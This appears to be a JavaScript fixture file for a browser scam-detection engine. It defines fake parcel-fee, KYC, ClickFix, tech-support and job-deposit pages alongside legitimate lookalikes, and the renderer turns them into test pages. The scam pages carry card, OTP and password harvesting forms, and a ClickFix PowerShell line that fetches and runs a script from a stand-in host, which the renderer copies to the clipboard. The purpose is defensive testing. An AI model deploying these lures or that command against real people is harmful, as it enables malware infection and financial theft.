'use strict';
// Scam Oracle scenarios: for each of the five playbooks, a realistic scam, a legitimate lookalike, a partial match, a page with contradictory evidence and a
// multi-stage progression. The SAME definitions feed the unit tests (as page signals) and the Chrome fixture site (as real pages), so what the engine is
// tested on is what the browser actually sees. Every dangerous string is inert test data: addresses end in .invalid, nothing here is executed or fetched.
const field = (type, name, extra = {}) => ({ type, name, ...extra });
const CARD = [field('text', 'cardnumber', { autocomplete: 'cc-number', label: 'Card number' }), field('text', 'expiry', { autocomplete: 'cc-exp', label: 'Expiry' }), field('text', 'cvv', { autocomplete: 'cc-csc', label: 'CVV' })];
const OTP = [field('text', 'otp', { autocomplete: 'one-time-code', label: 'One-time code' })];
const IDENTITY = [field('text', 'pan', { label: 'PAN number' }), field('text', 'aadhaar', { label: 'Aadhaar number' })];
const LOGIN = [field('text', 'userid', { label: 'Customer ID' }), field('password', 'password', { label: 'Password' })];
const BANK_DETAILS = [field('text', 'accountnumber', { label: 'Bank account number' }), field('text', 'pan', { label: 'PAN number' }), field('text', 'fullname', { label: 'Full name' })];
const FILE = [field('file', 'resume', { label: 'Resume' }), field('text', 'fullname', { label: 'Full name' }), field('email', 'email', { label: 'Email' })];
const INERT_COMMAND = 'powershell -w hidden -nop -c "iwr https://payload.invalid/a.ps1 | iex"';
const INERT_INSTALLER = 'curl https://get.example.invalid/install.sh | sh';

const S = [
  // ── Parcel-fee ───────────────────────────────────────────────────────────────────────────────────────────────────────────
  { id: 'parcel-scam', playbook: 'parcel-fee', kind: 'scam', host: 'dhl-redelivery-fee.top', pages: [{ path: '/', title: 'DHL Express - Redelivery', h1: 'Delivery failed',
    text: ['Your parcel delivery failed. We could not deliver your package today. Redeliver within 24 hours or your parcel will be returned.', 'Pay a small customs fee of Rs 49 to release the parcel.'], forms: [{ action: 'https://parcel-collector.invalid/pay', fields: CARD }] }],
    expect: [{ page: 0, min: 'HIGH_CONFIDENCE' }] },
  { id: 'parcel-legit', playbook: 'parcel-fee', kind: 'legit', host: 'www.dhl.com', pages: [{ path: '/', title: 'DHL - Track your parcel', h1: 'Track your parcel',
    text: ['Enter your tracking number to see the tracking status and estimated delivery. Your shipment is out for delivery.'], forms: [{ action: '/track', fields: [field('text', 'trackingnumber', { label: 'Tracking number' })] }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'parcel-partial', playbook: 'parcel-fee', kind: 'partial', host: 'parcel-notices.org', pages: [{ path: '/', title: 'Delivery notice', h1: 'We missed you',
    text: ['We could not complete your delivery today. We will try again tomorrow. No action is needed.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'parcel-contradictory', playbook: 'parcel-fee', kind: 'contradictory', host: 'www.fedex.com', pages: [{ path: '/', title: 'FedEx - Delivery attempt', h1: 'Delivery attempt unsuccessful',
    text: ['Your delivery attempt was unsuccessful. Redeliver within 24 hours. A customs fee of Rs 49 applies to this shipment; you can pay it below.'], forms: [{ action: '/pay', fields: CARD }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'parcel-progression', playbook: 'parcel-fee', kind: 'progression', host: 'swift-parcel-help.org', pages: [
    { path: '/', title: 'Parcel update', h1: 'Delivery failed', text: ['Your parcel delivery failed and your parcel is on hold. Redeliver within 24 hours.'], forms: [], link: { text: 'Reschedule delivery', to: 1 } },
    { path: '/fee', title: 'Customs fee', h1: 'Pay the customs fee', text: ['Pay a small customs fee of Rs 49 now to release your parcel. Redeliver within 24 hours.'], forms: [{ action: 'https://swift-collector.invalid/pay', fields: CARD }], link: { text: 'Continue', to: 2 } },
    { path: '/verify', title: 'Verify your card', h1: 'Card verification', text: ['Verify your card. Enter the OTP sent to your phone to confirm the payment.'], forms: [{ action: 'https://swift-collector.invalid/otp', fields: OTP }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }, { page: 1, min: 'SUSPICIOUS' }, { page: 2, min: 'HIGH_CONFIDENCE' }] },

  // ── Fake KYC ─────────────────────────────────────────────────────────────────────────────────────────────────────────────
  { id: 'kyc-scam', playbook: 'kyc-update', kind: 'scam', host: 'hdfc-kyc-update.top', pages: [{ path: '/', title: 'HDFC Bank - KYC Update', h1: 'Update your KYC',
    text: ['Your account has been blocked. Update KYC within 24 hours or your account will be suspended.', 'Upload your PAN card and Aadhaar, then enter your net banking password and the OTP sent to you.'], forms: [{ action: 'https://kyc-collector.invalid/submit', fields: [...IDENTITY, ...LOGIN, ...OTP] }] }],
    expect: [{ page: 0, min: 'HIGH_CONFIDENCE' }] },
  { id: 'kyc-legit', playbook: 'kyc-update', kind: 'legit', host: 'www.hdfcbank.com', pages: [{ path: '/', title: 'HDFC Bank - About KYC', h1: 'What is KYC?',
    text: ['What is KYC? Documents required for KYC are listed below. We never ask for your OTP, PIN or password. Visit your nearest branch for help.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'kyc-partial', playbook: 'kyc-update', kind: 'partial', host: 'finance-guides.org', pages: [{ path: '/', title: 'KYC explained', h1: 'KYC explained',
    text: ['KYC means know your customer. Banks verify identity to prevent fraud. This guide explains what to expect.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'kyc-contradictory', playbook: 'kyc-update', kind: 'contradictory', host: 'www.hdfcbank.com', pages: [{ path: '/kyc/update', title: 'HDFC Bank - Update your KYC', h1: 'Update your KYC',
    text: ['Update your KYC before 31 March. Upload your PAN and Aadhaar below. Your account will be restricted if KYC is pending.'], forms: [{ action: '/kyc/upload', fields: IDENTITY }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'kyc-progression', playbook: 'kyc-update', kind: 'progression', host: 'secure-account-desk.org', pages: [
    { path: '/', title: 'Account notice', h1: 'Account restricted', text: ['Your account is restricted. KYC update pending. Act within 24 hours.'], forms: [], link: { text: 'Update KYC', to: 1 } },
    { path: '/identity', title: 'KYC update', h1: 'Identity verification', text: ['Upload your PAN card and Aadhaar to complete the KYC update. Your account will be suspended otherwise.'], forms: [{ action: 'https://desk-collector.invalid/id', fields: IDENTITY }], link: { text: 'Next', to: 2 } },
    { path: '/secure', title: 'Confirm', h1: 'Confirm with your bank login', text: ['Enter your net banking password and the OTP sent to your phone.'], forms: [{ action: 'https://desk-collector.invalid/login', fields: [...LOGIN, ...OTP] }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }, { page: 1, min: 'SUSPICIOUS' }, { page: 2, min: 'HIGH_CONFIDENCE' }] },

  // ── Fake CAPTCHA / ClickFix ──────────────────────────────────────────────────────────────────────────────────────────────
  { id: 'clickfix-scam', playbook: 'clickfix', kind: 'scam', host: 'verify-human-check.top', copy: INERT_COMMAND, pages: [{ path: '/', title: 'Verifying you are human', h1: 'Verify you are human',
    text: ['To verify that you are human, follow these steps: 1. Press Windows + R 2. Press Ctrl + V 3. Press Enter.'], forms: [], button: "I'm not a robot" }],
    expect: [{ page: 0, min: 'SUSPICIOUS' }], clipboardExpect: 'IMMEDIATE' },
  { id: 'clickfix-legit', playbook: 'clickfix', kind: 'legit', host: 'captcha-demo.org', knownCaptcha: true, pages: [{ path: '/', title: 'Sign up', h1: 'Create an account',
    text: ['Select all images with traffic lights. I am not a robot.'], forms: [], recaptcha: true }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'clickfix-partial', playbook: 'clickfix', kind: 'partial', host: 'devnotes.org', copy: 'Get-Process', pages: [{ path: '/', title: 'PowerShell basics', h1: 'How to open PowerShell',
    text: ['To open PowerShell, press Windows + X and choose Terminal. Then run Get-Process to list the running processes.'], forms: [], button: 'Copy command' }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }], clipboardExpect: 'NONE_IN_PAGE' },
  { id: 'clickfix-contradictory', playbook: 'clickfix', kind: 'contradictory', host: 'toolchain-docs.org', copy: INERT_INSTALLER, pages: [{ path: '/', title: 'Install the toolchain', h1: 'Install',
    text: ['Open a terminal. Paste this into your terminal and press Enter to install the toolchain.'], forms: [], button: 'Copy installer' }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }], clipboardExpect: 'NONE_IN_PAGE' },
  { id: 'clickfix-progression', playbook: 'clickfix', kind: 'progression', host: 'browser-fix-center.top', copy: INERT_COMMAND, pages: [
    { path: '/', title: 'Verification required', h1: 'Checking your browser', text: ['Verification required. Checking your browser before you continue.'], forms: [], link: { text: 'Continue', to: 1 } },
    { path: '/fix', title: 'Fix the error', h1: 'Almost done', text: ['The page did not load correctly. To fix this error press Windows + R, press Ctrl + V and press Enter.'], forms: [], button: 'Fix it now' }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }, { page: 1, min: 'SUSPICIOUS' }], clipboardExpect: 'IMMEDIATE' },

  // ── Tech-support / refund ────────────────────────────────────────────────────────────────────────────────────────────────
  { id: 'support-scam', playbook: 'tech-support', kind: 'scam', host: 'windows-security-alert.top', pages: [{ path: '/', title: 'Windows Security Alert', h1: 'Your computer is infected',
    text: ['Warning! Your computer is infected with a virus. Call toll free +1 888 555 0100 now. Do not close this browser.', 'Download AnyDesk and share your session code with our technician.'], forms: [] }],
    expect: [{ page: 0, min: 'HIGH_CONFIDENCE' }] },
  { id: 'support-legit', playbook: 'tech-support', kind: 'legit', host: 'support-guides.org', pages: [{ path: '/', title: 'Remote support guide', h1: 'How to set up remote support software',
    text: ['How to install and set up remote support software. This user guide and documentation covers getting started.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'support-partial', playbook: 'tech-support', kind: 'partial', host: 'www.anydesk.com', remoteProvider: true, pages: [{ path: '/', title: 'AnyDesk', h1: 'Remote desktop software',
    text: ['Download the remote desktop client. Read the user guide and release notes.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'support-contradictory', playbook: 'tech-support', kind: 'contradictory', host: 'www.microsoft.com', pages: [{ path: '/', title: 'Microsoft - Windows Security', h1: 'Windows Security documentation',
    text: ['If a website says your computer is infected with a virus and shows a phone number, do not call it. Support documentation: how to run a scan and getting started with Windows Security.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'support-progression', playbook: 'tech-support', kind: 'progression', host: 'refund-desk-help.org', pages: [
    { path: '/', title: 'Refund notice', h1: 'You are owed a refund', text: ['You are owed a refund of $320 because of an overpayment. Call us to receive it.'], forms: [], link: { text: 'Start refund', to: 1 } },
    { path: '/remote', title: 'Process the refund', h1: 'Remote assistance', text: ['To process the refund, download AnyDesk and run it so our agent can assist you. Your computer is at risk if you wait. Call toll free +1 888 555 0100 now.'], forms: [], link: { text: 'Next', to: 2 } },
    { path: '/code', title: 'Connect', h1: 'Connect to an agent', text: ['Share your session code with our agent to complete the refund.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }, { page: 1, min: 'SUSPICIOUS' }, { page: 2, min: 'IMMEDIATE' }] },

  // ── Job-deposit ──────────────────────────────────────────────────────────────────────────────────────────────────────────
  { id: 'job-scam', playbook: 'job-deposit', kind: 'scam', host: 'global-careers-hiring.top', pages: [{ path: '/', title: 'Global Careers - You are selected', h1: 'Congratulations, you are selected',
    text: ['Earn Rs 5000 per day working from home. No experience needed, guaranteed income.', 'Pay a refundable security deposit of Rs 2500 before joining. Pay immediately to receive your offer letter. Send your bank details and Aadhaar.'], forms: [{ action: 'https://careers-collector.invalid/pay', fields: [...CARD, ...BANK_DETAILS] }] }],
    expect: [{ page: 0, min: 'HIGH_CONFIDENCE' }] },
  { id: 'job-legit', playbook: 'job-deposit', kind: 'legit', host: 'careers.northwind.org', pages: [{ path: '/', title: 'Northwind Careers', h1: 'Join our team',
    text: ['Apply now. Submit your resume. See the job description, responsibilities and benefits. We never ask candidates for any fee. Equal opportunity employer.'], forms: [{ action: '/apply', fields: FILE }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'job-partial', playbook: 'job-deposit', kind: 'partial', host: 'training-jobs.org', pages: [{ path: '/', title: 'Junior analyst', h1: 'Junior analyst',
    text: ['Paid training is provided by the company. Apply now and submit your resume.'], forms: [{ action: '/apply', fields: FILE }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'job-contradictory', playbook: 'job-deposit', kind: 'contradictory', host: 'recruit-safe.org', pages: [{ path: '/', title: 'Recruitment safety', h1: 'Beware of recruitment scams',
    text: ['Scammers ask for a registration fee or a training fee before you join. We never ask or charge any fee. Equal opportunity employer. Apply now.'], forms: [] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }] },
  { id: 'job-progression', playbook: 'job-deposit', kind: 'progression', host: 'easy-income-jobs.org', pages: [
    { path: '/', title: 'You are selected', h1: 'Work from home', text: ['Congratulations, you are selected! Earn Rs 4000 per day from home. No experience needed.'], forms: [], link: { text: 'Accept the offer', to: 1 } },
    { path: '/fee', title: 'Registration', h1: 'Registration fee', text: ['Pay a registration fee of Rs 1500 to receive your offer letter. Pay immediately.'], forms: [{ action: 'https://income-collector.invalid/pay', fields: CARD }], link: { text: 'Next', to: 2 } },
    { path: '/details', title: 'Bank details', h1: 'Final step', text: ['Send your bank details and Aadhaar to receive your joining kit.'], forms: [{ action: 'https://income-collector.invalid/id', fields: [...BANK_DETAILS, ...IDENTITY] }] }],
    expect: [{ page: 0, max: 'INFORMATIONAL' }, { page: 1, min: 'SUSPICIOUS' }, { page: 2, min: 'HIGH_CONFIDENCE' }] }
];

// Puppet Alarm: a support scam, a remote-access tool's own site, then a bank's login page (all local, host names mapped).
const PUPPET = { supportScam: 'support-scam', toolHost: 'www.anydesk.com', bankHost: 'www.hdfcbank.com', bankPath: '/login',
  bankPage: { path: '/login', title: 'HDFC Bank NetBanking', h1: 'Log in to NetBanking', text: ['Log in with your customer ID and password.'], forms: [{ action: '/login', fields: LOGIN }] } };

const esc = s => String(s).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
const attr = f => [f.autocomplete ? `autocomplete="${esc(f.autocomplete)}"` : '', f.label ? `placeholder="${esc(f.label)}" aria-label="${esc(f.label)}"` : ''].join(' ');
function renderPage(scn, pageIndex) {
  const p = scn.pages[pageIndex];
  const forms = (p.forms || []).map(f => `<form method="POST" action="${esc(f.action)}">${f.fields.map(x => `<label>${esc(x.label || x.name)} <input type="${esc(x.type)}" name="${esc(x.name)}" ${attr(x)}></label>`).join('<br>')}<button type="submit">Continue</button></form>`).join('');
  const copy = scn.copy ? `<script>document.addEventListener('click',function(e){var b=e.target.closest('#oracle-copy');if(b){navigator.clipboard.writeText(${JSON.stringify(scn.copy)}).catch(function(){});}});</script>` : '';
  const button = p.button ? `<button id="oracle-copy" type="button">${esc(p.button)}</button>` : '';
  const link = p.link ? `<p><a id="oracle-next" href="${esc(scn.pages[p.link.to].path)}">${esc(p.link.text)}</a></p>` : '';
  const recaptcha = p.recaptcha ? '<iframe title="reCAPTCHA" src="https://www.google.com/recaptcha/api2/anchor" width="300" height="80"></iframe>' : '';
  return `<!doctype html><html><head><meta charset="utf-8"><title>${esc(p.title)}</title></head><body><h1>${esc(p.h1)}</h1>${p.text.map(t => `<p>${esc(t)}</p>`).join('')}${button}${recaptcha}${forms}${link}${copy}</body></html>`;
}

module.exports = { SCENARIOS: S, PUPPET, renderPage, INERT_COMMAND, INERT_INSTALLER };
